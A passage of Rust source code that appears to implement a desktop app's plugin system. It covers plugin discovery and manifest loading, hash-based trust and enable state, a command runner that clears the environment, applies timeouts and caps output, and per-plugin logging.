    /// Canonical plugin dir (as found when canonicalization fails).
    pub dir: PathBuf,
    /// The project the plugin belongs to (project scope) or runs for.
    pub project_root: Option<PathBuf>,
    pub loaded: Result<Loaded, String>,
    /// Set when `loaded` is the last good manifest because the one on disk is
    /// broken: why the current file does not load.
    pub stale_error: Option<String>,
    /// A user plugin hidden by a project plugin with the same id.
    pub shadowed: bool,
    /// A user plugin the app installed from its resources (J-2a): unlike the
    /// user's own plugins it waits for the user's trust, like a project one.
    pub bundled: bool,
    /// A bundled plugin whose folder still hashes to the app's own copy in
    /// Resources (see [`is_builtin`]): trusted without asking.
    pub builtin: bool,
}

pub(crate) fn project_plugins_dir(project: &Path) -> PathBuf {
    project.join(".ante").join("plugins")
}

/// The last manifest of each plugin folder that loaded, so one broken edit
/// does not stop a running plugin (commands, schedules, panels, menu items).
static LAST_GOOD: std::sync::LazyLock<Mutex<HashMap<PathBuf, Loaded>>> =
    std::sync::LazyLock::new(|| Mutex::new(HashMap::new()));

/// The last good version of `dir`, but only while everything but the
/// manifest is byte-identical to what it was reviewed with: a project
/// plugin's trust is the trust hash of that exact folder, so a script edited
/// next to a broken manifest must not keep running under the old trust.
fn last_good(dir: &Path) -> Option<Loaded> {
    let good = LAST_GOOD.lock().unwrap().get(dir).cloned()?;
    (rest_hash(dir).ok().as_deref() == Some(good.rest_hash.as_str())).then_some(good)
}

fn load_plugin(dir: &Path, folder: &str, scope: Scope, project: Option<&Path>) -> Plugin {
    let canonical = std::fs::canonicalize(dir).unwrap_or_else(|_| dir.to_path_buf());
    let loaded = (|| {
        if !valid_id(folder) {
            return Err(format!("Folder name \"{folder}\" must match ^[a-z0-9][a-z0-9-]*$"));
        }
        if RESERVED_IDS.contains(&folder) {
            return Err(format!("\"{folder}\" is a reserved id"));
        }
        let path = canonical.join(MANIFEST);
        let meta = std::fs::metadata(&path).map_err(|_| format!("{MANIFEST} is missing"))?;
        if meta.len() > MAX_MANIFEST {
            return Err(format!("{MANIFEST} is larger than 256 KB"));
        }
        let raw = std::fs::read(&path).map_err(|e| format!("Cannot read {MANIFEST}: {e}"))?;
        parse_manifest(&raw, &canonical, folder)
    })();
    let (loaded, stale_error) = match loaded {
        Ok(good) => {
            LAST_GOOD.lock().unwrap().insert(canonical.clone(), good.clone());
            (Ok(good), None)
        }
        Err(error) => match last_good(&canonical) {
            Some(good) => (Ok(good), Some(error)),
            None => (Err(error), None),
        },
    };
    // A packaged extension (`.ante-extension`, written by the installer) is
    // trusted like a bundled one: by the hash recorded when it was installed,
    // so a folder edited afterwards waits for the user's review again.
    let bundled = scope == Scope::User
        && (canonical.join(BUNDLED_MARKER).is_file() || canonical.join(extensions::EXT_MARKER).is_file());
    let builtin = bundled && is_builtin(folder, &canonical);
    Plugin {
        id: folder.to_string(),
        scope,
        dir: canonical,
        project_root: project.map(Path::to_path_buf),
        loaded,
        stale_error,
        shadowed: false,
        bundled,
        builtin,
    }
}

fn scan_root(root: &Path, scope: Scope, project: Option<&Path>) -> Vec<Plugin> {
    let Ok(entries) = std::fs::read_dir(root) else { return Vec::new() };
    let mut dirs: Vec<(String, PathBuf)> = entries
        .flatten()
        .filter(|e| e.path().is_dir())
        .filter_map(|e| Some((e.file_name().to_str()?.to_string(), e.path())))
        .filter(|(name, _)| !name.starts_with('.'))
        .filter(|(name, _)| !(scope == Scope::User && RESERVED_IDS.contains(&name.as_str())))
        .collect();
    dirs.sort();
    dirs.truncate(MAX_PLUGINS_PER_ROOT);
    dirs.iter()
        .map(|(name, path)| load_plugin(path, name, scope, project))
        .collect()
}

/// Project plugins first, then user plugins (shadowed ones marked).
pub(crate) fn discover(project: Option<&Path>, user_root: &Path) -> Vec<Plugin> {
    let mut out = project
        .map(|p| scan_root(&project_plugins_dir(p), Scope::Project, Some(p)))
        .unwrap_or_default();
    let taken: BTreeSet<String> = out.iter().map(|p| p.id.clone()).collect();
    for mut plugin in scan_root(user_root, Scope::User, project) {
        plugin.shadowed = taken.contains(&plugin.id);
        out.push(plugin);
    }
    out
}

// ---------------------------------------------------------------------------
// Trust / enable state

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase", default)]
pub struct PluginState {
    /// Canonical project path → plugin id → trusted hash.
    pub trust: BTreeMap<String, BTreeMap<String, String>>,
    /// Keys from [`enable_key`] of plugins turned off.
    pub disabled: BTreeSet<String>,
    /// Schedule key → epoch minute it last fired.
    pub schedule_last: BTreeMap<String, i64>,
    /// Canonical project path → SHA-256 of the `.ante/worktree-setup` script
    /// the user approved (see `workspace_files`). A changed script asks again.
    pub setup_scripts: BTreeMap<String, String>,
    /// Canonical project path → approved SHA-256 of `.ante/swarm-check`.
    pub swarm_checks: BTreeMap<String, String>,
    /// `plugin-<id>-<name>` servers the app registered in Ante's user
    /// `settings.json` (only these are ever changed or removed there).
    pub mcp_owned: BTreeSet<String>,
    /// Bundled plugin id → trusted hash (bundled plugins are user scope but
    /// still need the user's trust; a new bundled version asks again).
    pub bundled_trust: BTreeMap<String, String>,
    /// Trust hashes of plugins that were trusted when the prompt showed all that they start (see [`starts_unasked`]).
    #[serde(skip_serializing_if = "BTreeSet::is_empty")]
    pub shown: BTreeSet<String>,
    /// The file could not be read once, and with it which plugins were off. Since then only those in `chosen` run:
    /// one in a project that is opened later may have been off as well.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub paused: bool,
    /// Keys from [`enable_key`] of plugins turned on since.
    #[serde(skip_serializing_if = "BTreeSet::is_empty")]
    pub chosen: BTreeSet<String>,
    /// That file is the only record of the choices, because it could not be copied. It is not replaced.
    #[serde(skip)]
    only_record: bool,
}

pub(crate) fn path_key(path: &Path) -> String {
    path.to_string_lossy().into_owned()
}

pub(crate) fn enable_key(plugin: &Plugin) -> String {
    match (plugin.scope, &plugin.project_root) {
        (Scope::Project, Some(root)) => format!("project:{}:{}", path_key(root), plugin.id),
        _ => format!("user:{}", plugin.id),
    }
}

impl PluginState {
    pub(crate) fn load(path: &Path) -> Self {
        let raw = match std::fs::read(path) {
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Self::default(),
            raw => raw,
        };
        if let Some(state) = raw.as_ref().ok().and_then(|raw| serde_json::from_slice(raw).ok()) {
            return state;
        }
        // The next save replaces the file. The first copy is the one with the person's choices.
        let kept = crate::kept::keep(path).is_ok();
        Self { paused: true, only_record: !kept, ..Self::default() }
    }

    fn set_enabled(&mut self, plugin: &Plugin, enabled: bool) {
        let key = enable_key(plugin);
        if enabled {
            self.disabled.remove(&key);
            if self.paused {
                self.chosen.insert(key);
            }
        } else {
            self.chosen.remove(&key);
            self.disabled.insert(key);
        }
    }

    /// Off only because the choice was lost.
    fn is_undecided(&self, plugin: &Plugin) -> bool {
        let key = enable_key(plugin);
        self.paused && !self.chosen.contains(&key) && !self.disabled.contains(&key)
    }

    pub(crate) fn save(&self, path: &Path) -> Result<(), String> {
        if self.only_record {
            return Err(format!("{} could not be read or copied, so your plugin choices are not saved over it. Move that file away, then try again.", path.display()));
        }
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        let tmp = path.with_extension(format!("json.{}.tmp", std::process::id()));
        let bytes = serde_json::to_vec_pretty(self).map_err(|e| e.to_string())?;
        std::fs::write(&tmp, bytes).map_err(|e| e.to_string())?;
        std::fs::rename(&tmp, path).map_err(|e| e.to_string())
    }

    pub(crate) fn trusted_hash(&self, plugin: &Plugin) -> Option<&String> {
        if plugin.scope == Scope::User {
            return plugin.bundled.then(|| self.bundled_trust.get(&plugin.id)).flatten();
        }
        let root = plugin.project_root.as_ref()?;
        self.trust.get(&path_key(root))?.get(&plugin.id)
    }

    pub(crate) fn is_trusted(&self, plugin: &Plugin) -> bool {
        match plugin.scope {
            Scope::User if !plugin.bundled || plugin.builtin => true,
            Scope::User | Scope::Project => self.trusts_these_files(plugin) && !self.trusted_unseen(plugin),
        }
    }

    fn trusts_these_files(&self, plugin: &Plugin) -> bool {
        plugin.loaded.as_ref().is_ok_and(|loaded| self.trusted_hash(plugin) == Some(&loaded.hash))
    }

    /// The person trusted exactly these files, but the prompt did not show what they start. That trust does not count.
    fn trusted_unseen(&self, plugin: &Plugin) -> bool {
        !plugin.builtin
            && self.trusts_these_files(plugin)
            && plugin.loaded.as_ref().is_ok_and(|loaded| starts_unasked(&loaded.manifest) && !self.shown.contains(&loaded.hash))
    }

    pub(crate) fn is_enabled(&self, plugin: &Plugin) -> bool {
        !self.disabled.contains(&enable_key(plugin)) && !self.is_undecided(plugin)
    }

    /// Valid, not shadowed, trusted and enabled: its commands may run.
    pub(crate) fn is_active(&self, plugin: &Plugin) -> bool {
        plugin.loaded.is_ok() && !plugin.shadowed && self.is_trusted(plugin) && self.is_enabled(plugin)
    }
}

/// Whether a plugin has what the trust prompt did not show up to 0.17.7, or only named: servers that Ante starts in every
/// project, what runs on a schedule or for the menu bar, and prompts.
fn starts_unasked(manifest: &Manifest) -> bool {
    manifest.mcp_servers.as_ref().is_some_and(|servers| !servers.is_empty())
        || !manifest.schedules.is_empty()
        || manifest.menu_bar.iter().any(|item| item.value.is_some() || item.action.prompt.is_some())
}

// ---------------------------------------------------------------------------
// Listing

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CommandInfo {
    pub name: String,
    pub summary: String,
    pub input_schema: Value,
    pub mutates: bool,
    pub destructive: bool,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScheduleInfo {
    pub cron: String,
    pub command: Option<String>,
    pub prompt: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PanelInfo {
    pub id: String,
    pub title: String,
    /// Extra https origins the panel may fetch from.
    pub connect: Vec<String>,
    /// Set for a panel that shows a service in the preview pane.
    pub service: Option<String>,
    /// Path opened on the service (default `/`).
    pub path: String,
    pub nav: bool,
    pub icon: String,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ServiceInfo {
    pub id: String,
    pub run: String,
    pub ready_path: String,
    pub start_timeout_sec: u64,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PluginInfo {
    pub id: String,
    pub scope: Scope,
    pub dir: String,
    pub project_root: Option<String>,
    /// The trust hash of what is on disk now (None: invalid). The trust
    /// dialog sends it back so a plugin changed after review is not trusted.
    pub hash: Option<String>,
    pub name: String,
    pub description: String,
    pub error: Option<String>,
    pub trusted: bool,
    /// A project plugin that was trusted before but changed since.
    pub trust_changed: bool,
    /// Trusted as it is, before the prompt showed all that it starts: it asks once more.
    pub review_again: bool,
    pub enabled: bool,
    pub shadowed: bool,
    pub active: bool,
    pub commands: Vec<CommandInfo>,
    pub schedules: Vec<ScheduleInfo>,
    pub panels: Vec<PanelInfo>,
    /// Local servers the plugin runs (listed in the trust dialog).
    pub services: Vec<ServiceInfo>,
    /// Installed from the app's resources; needs trust like a project plugin.
    pub bundled: bool,
    /// Bundled and unmodified: the app's own copy, trusted without asking.
    pub builtin: bool,
    /// Set while the last good manifest keeps running because the one on
    /// disk is broken: the error to fix.
    pub stale_error: Option<String>,
    pub has_skills: bool,
    pub has_instructions: bool,
    pub has_mcp_servers: bool,
    /// Only while the plugin waits for trust, for the prompt.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub review: Option<PluginReview>,
}

/// All that a plugin tells the app and the agents, as it stands in its files.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PluginReview {
    pub manifest: Manifest,
    /// What agents are given of `instructions.md`.
    pub instructions: Option<String>,
    pub skills: Vec<SkillText>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SkillText {
    pub name: String,
    pub text: String,
    /// It is longer than what is shown.
    pub cut: bool,
    /// How many other files its folder has. An agent can read them, too.
    pub more: usize,
}

fn files_in(dir: &Path) -> usize {
    std::fs::read_dir(dir).map_or(0, |entries| {
        entries.flatten().map(|entry| if entry.file_type().is_ok_and(|kind| kind.is_dir()) { files_in(&entry.path()) } else { 1 }).sum()
    })
}

fn review(plugin: &Plugin) -> Option<PluginReview> {
    let read = |path: &Path| crate::workspace_files::read_rules_file(path, Some(&plugin.dir));
    let mut folders: Vec<PathBuf> = std::fs::read_dir(plugin.dir.join("skills"))
        .map(|entries| entries.flatten().map(|entry| entry.path()).filter(|path| path.is_dir()).collect())
        .unwrap_or_default();
    folders.sort();
    let skills = folders.iter().map(|dir| {
        let file = ["SKILL.md", "skill.md"].map(|name| dir.join(name)).into_iter().find(|file| file.is_file());
        SkillText {
            name: dir.file_name().unwrap_or_default().to_string_lossy().into_owned(),
            text: file.as_deref().and_then(read).unwrap_or_default(),
            cut: file.as_deref().and_then(|file| std::fs::metadata(file).ok()).is_some_and(|meta| meta.len() > crate::workspace_files::RULES_CAP as u64),
            more: files_in(dir).saturating_sub(usize::from(file.is_some())),
        }
    });
    let loaded = plugin.loaded.as_ref().ok()?;
    let review = PluginReview {
        manifest: loaded.manifest.clone(),
        instructions: read(&plugin.dir.join("instructions.md")),
        skills: skills.collect(),
    };
    // The texts have to be those of the hash that Trust sends back.
    let raw = std::fs::read(plugin.dir.join(MANIFEST)).ok()?;
    (trust_hash_pair(&raw, &plugin.dir, TRUST_MAX_FILES, TRUST_MAX_BYTES).ok()?.0 == loaded.hash).then_some(review)
}

pub(crate) fn info(plugin: &Plugin, state: &PluginState) -> PluginInfo {
    let trusted = state.is_trusted(plugin);
    let services: Vec<ServiceInfo> = match &plugin.loaded {
        Ok(loaded) => loaded
            .manifest
            .services
            .iter()
            .map(|s| ServiceInfo {
                id: s.id.clone(),
                run: s.run.clone(),
                ready_path: s.ready_path.clone().unwrap_or_else(|| "/".into()),
                start_timeout_sec: s.start_timeout_sec.unwrap_or(DEFAULT_SERVICE_TIMEOUT),
            })
            .collect(),
        Err(_) => Vec::new(),
    };
    let (name, description, error, commands, schedules, panels, has_mcp) = match &plugin.loaded {
        Ok(loaded) => {
            let m = &loaded.manifest;
            (
                m.name.clone(),
                m.description.clone(),
                None,
                m.commands
                    .iter()
                    .map(|c| CommandInfo {
                        name: c.name.clone(),
                        summary: c.summary.clone(),
                        input_schema: c.input_schema.clone(),
                        mutates: c.mutates || c.destructive,
                        destructive: c.destructive,
                    })
                    .collect(),
                m.schedules
                    .iter()
                    .map(|s| ScheduleInfo {
                        cron: s.cron.clone(),
                        command: s.command.clone(),
                        prompt: s.prompt.clone(),
                    })
                    .collect(),
                m.panels
                    .iter()
                    .map(|p| PanelInfo {
                        id: p.id.clone(),
                        title: p.title.clone(),
                        connect: p.connect.clone(),
                        service: p.service.clone(),
                        path: p.path.clone().unwrap_or_else(|| "/".into()),
                        nav: p.nav,
                        icon: p.icon.clone().unwrap_or_else(|| DEFAULT_PANEL_ICON.into()),
                    })
                    .collect(),
                m.mcp_servers.as_ref().is_some_and(|s| !s.is_empty()),
            )
        }
        Err(error) => (
            plugin.id.clone(),
            String::new(),
            Some(error.clone()),
            Vec::new(),
            Vec::new(),
            Vec::new(),
            false,
        ),
    };
    PluginInfo {
        id: plugin.id.clone(),
        scope: plugin.scope,
        dir: path_key(&plugin.dir),
        project_root: plugin.project_root.as_deref().map(path_key),
        hash: plugin.loaded.as_ref().ok().map(|l| l.hash.clone()),
        name,
        description,
        error,
        trusted,
        trust_changed: (plugin.scope == Scope::Project || plugin.bundled)
            && !plugin.builtin
            && !trusted
            && !state.trusts_these_files(plugin)
            && state.trusted_hash(plugin).is_some(),
        review_again: state.trusted_unseen(plugin),
        enabled: state.is_enabled(plugin),
        shadowed: plugin.shadowed,
        active: state.is_active(plugin),
        commands,
        schedules,
        panels,
        services,
        bundled: plugin.bundled,
        builtin: plugin.builtin,
        stale_error: plugin.stale_error.clone(),
        has_skills: plugin.dir.join("skills").is_dir(),
        has_instructions: plugin.dir.join("instructions.md").is_file(),
        has_mcp_servers: has_mcp,
        review: (!trusted).then(|| review(plugin)).flatten(),
    }
}

// ---------------------------------------------------------------------------
// Command runner

pub(crate) struct RunRequest<'a> {
    pub plugin_id: &'a str,
    pub command: &'a str,
    pub exe: &'a Path,
    pub plugin_dir: &'a Path,
    pub cwd: &'a Path,
    pub project_root: Option<&'a Path>,
    pub input: &'a Value,
    pub timeout: Duration,
    pub path_env: Option<String>,
}

#[derive(Debug, Default)]
pub(crate) struct RunResult {
    pub exit_code: Option<i32>,
    pub stdout: Vec<u8>,
    pub stderr: Vec<u8>,
    pub timed_out: bool,
    pub oversize: bool,
    pub millis: u128,
}

/// Environment a plugin process may see. Everything else (app tokens such as
/// `ANTE_DESKTOP_APP_TOKEN`, provider keys) is dropped.
#[cfg(not(windows))]
pub(crate) const PASS_ENV: [&str; 9] = ["HOME", "USER", "LOGNAME", "SHELL", "LANG", "LC_ALL", "LC_CTYPE", "TMPDIR", "TZ"];
#[cfg(windows)]
pub(crate) const PASS_ENV: [&str; 11] = [
    "SystemRoot", "SystemDrive", "WINDIR", "TEMP", "TMP", "USERPROFILE", "APPDATA",
    "LOCALAPPDATA", "PATHEXT", "COMSPEC", "USERNAME",
];

fn read_capped(
    mut from: impl Read,
    cap: usize,
    overflow: Option<Arc<AtomicBool>>,
) -> Vec<u8> {
    let mut out = Vec::new();
    let mut buf = [0u8; 16 * 1024];
    loop {
        match from.read(&mut buf) {
            Ok(0) | Err(_) => break,
            Ok(n) => {
                let room = cap.saturating_sub(out.len());
                out.extend_from_slice(&buf[..n.min(room)]);
                if n > room {
                    if let Some(flag) = &overflow {
                        flag.store(true, Ordering::SeqCst);
                        break;
                    }
                    // stderr: keep draining so the child never blocks on it.
                }
            }
        }
    }
    out
}

#[cfg(unix)]
fn kill_group(pid: u32) {
    // SAFETY: plain syscall; the group was created for this child.
    unsafe {
        libc::kill(-(pid as libc::pid_t), libc::SIGKILL);
    }
}

/// Some(true) once the child has exited but is not reaped yet (a zombie, so
/// its pid — and the process group id — cannot be reused). None: unknown.
#[cfg(unix)]
pub(crate) fn exited_unreaped(pid: u32) -> Option<bool> {
    // SAFETY: waitid with WNOWAIT only inspects our own child; siginfo is
    // zeroed so si_pid stays 0 when nothing changed (WNOHANG).
    unsafe {
        let mut info: libc::siginfo_t = std::mem::zeroed();
        let rc = libc::waitid(
            libc::P_PID,
            pid as libc::id_t,
            &mut info,
            libc::WEXITED | libc::WNOHANG | libc::WNOWAIT,
        );
        if rc != 0 {
            return None;
        }
        #[cfg(any(target_os = "linux", target_os = "android"))]
        let exited = info.si_pid() != 0;
        #[cfg(not(any(target_os = "linux", target_os = "android")))]
        let exited = info.si_pid != 0;
        Some(exited)
    }
}

/// K-5: the Node runtime first-party plugins run on. The bundled copy
/// (`resources/node/bin/node`) wins; otherwise the system `node` on the GUI
/// search path (dev builds, or a build made without `fetch-node`).
pub(crate) fn runtime_node() -> Option<PathBuf> {
    if let Some(bundled) = bundled_node() {
        return Some(bundled);
    }
    let name = if cfg!(windows) { "node.exe" } else { "node" };
    std::env::split_paths(&crate::harness::cached_gui_search_path())
        .map(|dir| dir.join(name))
        .find(|p| p.is_file())
}

fn bundled_node() -> Option<PathBuf> {
    let name = if cfg!(windows) { "node.exe" } else { "node" };
    let node = crate::onboarding::resource_dir()?.join("node/bin").join(name);
    node.is_file().then_some(node)
}

/// `resources/apps/<id>`: a first-party app shipped inside the bundle.
pub(crate) fn bundled_app_dir(id: &str) -> Option<PathBuf> {
    if !valid_id(id) {
        return None;
    }
    let dir = crate::onboarding::resource_dir()?.join("apps").join(id);
    dir.is_dir().then_some(dir)
}

fn bundled_apps_root() -> Option<PathBuf> {
    let dir = crate::onboarding::resource_dir()?.join("apps");
    dir.is_dir().then_some(dir)
}

/// PATH for a plugin process: the bundled node's directory goes first.
fn path_with_runtime(path_env: Option<String>) -> Option<String> {
    let Some(dir) = bundled_node().and_then(|n| n.parent().map(Path::to_path_buf)) else {
        return path_env;
    };
    let rest = path_env.or_else(|| std::env::var("PATH").ok()).unwrap_or_default();
    Some(prepend_path(&dir, &rest))
}

fn prepend_path(dir: &Path, rest: &str) -> String {
    let mut parts = vec![dir.to_path_buf()];
    parts.extend(std::env::split_paths(rest).filter(|p| !p.as_os_str().is_empty() && p != dir));
    std::env::join_paths(parts)
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_else(|_| rest.to_string())
}

/// `ANTE_NODE` (the runtime above) and `ANTE_APPS_DIR` for every plugin
/// command and service. `ANTE_APPS_DIR` is the installed extension's own
/// runtime folder (`<app data>/extensions/<id>/runtime`) when `plugin_dir` is
/// a packaged extension; otherwise the bundled apps root of a build that still
/// ships `Resources/apps`.
pub(crate) fn apply_runtime_env(cmd: &mut Command, plugin_dir: &Path) {
    if let Some(node) = runtime_node() {
        cmd.env("ANTE_NODE", node);
    }
    if let Some(apps) = extensions::runtime_dir_for_plugin(plugin_dir).or_else(bundled_apps_root) {
        cmd.env("ANTE_APPS_DIR", apps);
    }
}

pub(crate) fn spawn_and_wait(req: &RunRequest) -> Result<RunResult, String> {
    let started = Instant::now();
    let mut cmd = Command::new(req.exe);
    cmd.current_dir(req.cwd)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .env_clear();
    for key in PASS_ENV {
        if let Some(value) = std::env::var_os(key) {
            cmd.env(key, value);
        }
    }
    if let Some(path) = &req.path_env {
        cmd.env("PATH", path);
    } else if let Some(path) = std::env::var_os("PATH") {
        cmd.env("PATH", path);
    }
    apply_runtime_env(&mut cmd, req.plugin_dir);
    cmd.env("ANTE_PLUGIN_ID", req.plugin_id)
        .env("ANTE_PLUGIN_COMMAND", req.command)
        .env("ANTE_PLUGIN_DIR", req.plugin_dir)
        .env(
            "ANTE_PROJECT_ROOT",
            req.project_root.map(|p| p.as_os_str().to_owned()).unwrap_or_default(),
        );
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        cmd.process_group(0);
    }
    crate::disclaim::apply_cleared(&mut cmd);
    let mut child = cmd
        .spawn()
        .map_err(|e| format!("Could not start {}: {e}", req.exe.display()))?;
    let pid = child.id();

    let input = serde_json::to_vec(req.input).map_err(|e| e.to_string())?;
    if let Some(mut stdin) = child.stdin.take() {
        std::thread::spawn(move || {
            let _ = stdin.write_all(&input);
        });
    }
    let overflow = Arc::new(AtomicBool::new(false));
    let (out_tx, out_rx) = mpsc::channel();
    let (err_tx, err_rx) = mpsc::channel();
    if let Some(stdout) = child.stdout.take() {
        let flag = overflow.clone();
        std::thread::spawn(move || {
            let _ = out_tx.send(read_capped(stdout, MAX_OUTPUT, Some(flag)));
        });
    }
    if let Some(stderr) = child.stderr.take() {
        std::thread::spawn(move || {
            let _ = err_tx.send(read_capped(stderr, MAX_STDERR, None));
        });
    }

    let mut result = RunResult::default();
    let kill = |child: &mut std::process::Child| {
        #[cfg(unix)]
        kill_group(pid);
        let _ = child.kill();
    };
    let status = loop {
        // Background children left holding the pipes would keep the readers
        // open, so the group is killed — but only while the leader is still
        // unreaped, never after (its pid/pgid could belong to someone else).
        #[cfg(unix)]
        let poll = match exited_unreaped(pid) {
            Some(true) => {
                kill_group(pid);
                true
            }
            Some(false) => false,
            None => true,
        };
        #[cfg(not(unix))]
        let poll = true;
        if poll {
            match child.try_wait() {
                Ok(Some(status)) => break Some(status),
                Ok(None) => {}
                Err(_) => break None,
            }
        }
        if overflow.load(Ordering::SeqCst) {
            result.oversize = true;
            kill(&mut child);
            break child.wait().ok();
        }
        if started.elapsed() >= req.timeout {
            result.timed_out = true;
            kill(&mut child);
            break child.wait().ok();
        }
        std::thread::sleep(Duration::from_millis(10));
    };
    result.exit_code = status.and_then(|s| s.code());
    result.stdout = out_rx.recv_timeout(Duration::from_secs(2)).unwrap_or_default();
    result.stderr = err_rx.recv_timeout(Duration::from_secs(2)).unwrap_or_default();
    if overflow.load(Ordering::SeqCst) {
        result.oversize = true;
    }
    result.millis = started.elapsed().as_millis();
    Ok(result)
}

fn tail(bytes: &[u8], max: usize) -> String {
    let text = String::from_utf8_lossy(bytes);
    let text = text.trim();
    let count = text.chars().count();
    if count <= max {
        return text.to_string();
    }
    let skip = count - max;
    format!("…{}", text.chars().skip(skip).collect::<String>())
}

pub(crate) fn interpret(result: &RunResult, timeout: Duration) -> Result<Value, String> {
    if result.oversize {
        return Err("Plugin output exceeds 1 MB".into());
    }
    if result.timed_out {
        return Err(format!("Plugin command timed out after {}s", timeout.as_secs()));
    }
    if result.exit_code != Some(0) {
        let code = result
            .exit_code
            .map(|c| c.to_string())
            .unwrap_or_else(|| "signal".into());
        let stderr = tail(&result.stderr, 600);
        return Err(if stderr.is_empty() {
            format!("Plugin command failed (exit {code})")
        } else {
            format!("Plugin command failed (exit {code}): {stderr}")
        });
    }
    let text = String::from_utf8_lossy(&result.stdout);
    if text.trim().is_empty() {
        return Ok(Value::Null);
    }
    serde_json::from_str(text.trim())
        .map_err(|e| format!("Plugin command printed invalid JSON on stdout: {e}"))
}

// ---------------------------------------------------------------------------
// Logs

pub(crate) fn log_path(log_dir: &Path, id: &str) -> PathBuf {
    log_dir.join(format!("{id}.log"))
}

pub(crate) fn utc_stamp(millis: i64) -> String {
    let Ok(t) = time::OffsetDateTime::from_unix_timestamp(millis / 1000) else {
        return millis.to_string();
    };
    format!(
        "{:04}-{:02}-{:02} {:02}:{:02}:{:02}Z",
        t.year(),
        u8::from(t.month()),
        t.day(),
        t.hour(),
        t.minute(),
        t.second()
    )
}

/// Appends one entry; a log at or past [`LOG_ROTATE`] moves to `<id>.log.1`.
pub(crate) fn append_log(log_dir: &Path, id: &str, entry: &str) {
    if std::fs::create_dir_all(log_dir).is_err() {
        return;
    }
    let path = log_path(log_dir, id);
    if std::fs::metadata(&path).is_ok_and(|m| m.len() >= LOG_ROTATE) {
        let _ = std::fs::rename(&path, log_dir.join(format!("{id}.log.1")));
    }
    if let Ok(mut file) = std::fs::OpenOptions::new().create(true).append(true).open(&path) {
        let _ = file.write_all(entry.as_bytes());
    }
}

fn log_run(log_dir: &Path, id: &str, command: &str, origin: &str, result: Result<&RunResult, &str>) {
    let stamp = utc_stamp(crate::session_store::now_millis());
    let entry = match result {
        Ok(run) => {
            let status = if run.timed_out {
                "timeout".to_string()
            } else if run.oversize {
                "output>1MB".to_string()
            } else {
                run.exit_code.map(|c| format!("exit={c}")).unwrap_or_else(|| "signal".into())
            };
            let mut entry = format!("[{stamp}] {command} ({origin}) {status} {}ms\n", run.millis);
            let stderr = String::from_utf8_lossy(&run.stderr);
            if !stderr.trim().is_empty() {
                entry.push_str(stderr.trim_end());
                entry.push('\n');
            }
            entry
        }
        Err(error) => format!("[{stamp}] {command} ({origin}) error: {error}\n"),
    };
    append_log(log_dir, id, &entry);
}

pub(crate) fn read_log(log_dir: &Path, id: &str, max_bytes: usize) -> String {
    let Ok(bytes) = std::fs::read(log_path(log_dir, id)) else { return String::new() };
    let start = bytes.len().saturating_sub(max_bytes);
    String::from_utf8_lossy(&bytes[start..]).into_owned()
}

// ---------------------------------------------------------------------------
// Running a command of a discovered plugin

#[derive(Debug, Clone)]
pub(crate) struct Paths {
    pub user_root: PathBuf,
    pub log_dir: PathBuf,
    pub state_file: PathBuf,
}

impl Paths {
    pub(crate) fn under(app_data: &Path) -> Self {
        let user_root = app_data.join("plugins");
        Self {
            log_dir: user_root.join("logs"),
            state_file: user_root.join("state.json"),
            user_root,
        }
    }
}

/// Runs `plugin.<id>.<command>` for `project` (None: a user plugin outside any
/// project; cwd = home). Re-hashes before running so a project plugin edited
/// after trust never runs unreviewed.
pub(crate) fn run_plugin_command(
    paths: &Paths,
    project: Option<&Path>,
    id: &str,
    command: &str,
    input: &Value,
    origin: &str,
    path_env: Option<String>,
) -> Result<Value, String> {
    let path_env = path_with_runtime(path_env);
    if !input.is_object() {
        return Err("input must be a JSON object".into());
    }
    let state = PluginState::load(&paths.state_file);
    let plugins = discover(project, &paths.user_root);
    let plugin = plugins
        .iter()
        .find(|p| p.id == id && !p.shadowed)
        .ok_or_else(|| format!("No plugin \"{id}\""))?;
    let loaded = plugin.loaded.as_ref().map_err(|e| format!("Plugin \"{id}\" is invalid: {e}"))?;
    if !state.is_trusted(plugin) {
        return Err(format!(
            "Plugin \"{id}\" is not trusted for this project. Ask the user to trust it in Settings › Plugins."
        ));
    }
    if !state.is_enabled(plugin) {
        return Err(format!("Plugin \"{id}\" is disabled"));
    }
    let index = loaded
        .manifest
        .commands
        .iter()
        .position(|c| c.name == command)
        .ok_or_else(|| format!("Plugin \"{id}\" has no command \"{command}\""))?;
    let spec = &loaded.manifest.commands[index];
    let timeout = Duration::from_secs(spec.timeout_sec.unwrap_or(DEFAULT_TIMEOUT));
    let home = crate::dirs_home().map(PathBuf::from);
    // `permissions.filesystem: "none"` (packaged extensions): the command is
    // not pointed at the project (no ANTE_PROJECT_ROOT, cwd = its own folder).
    // It still runs as the user: this is a contract the host keeps, not a sandbox.
    let project = if extensions::wants_project(&loaded.manifest) { project } else { None };
    let cwd = match project {
        Some(p) => p.to_path_buf(),
        None if !extensions::wants_project(&loaded.manifest) => plugin.dir.clone(),
        None => home.unwrap_or_else(|| plugin.dir.clone()),
    };
    let req = RunRequest {
        plugin_id: id,
        command,
        exe: &loaded.command_paths[index],
        plugin_dir: &plugin.dir,
        cwd: &cwd,
        project_root: project,
        input,
        timeout,
        path_env,
    };
    match spawn_and_wait(&req) {
        Ok(result) => {
            log_run(&paths.log_dir, id, command, origin, Ok(&result));
            interpret(&result, timeout)
        }
        Err(error) => {
            log_run(&paths.log_dir, id, command, origin, Err(&error));
            Err(error)
        }
    }
}

// ---------------------------------------------------------------------------
// Services (J-2a): the trust gate and the stop-on-change sweep. The runtime
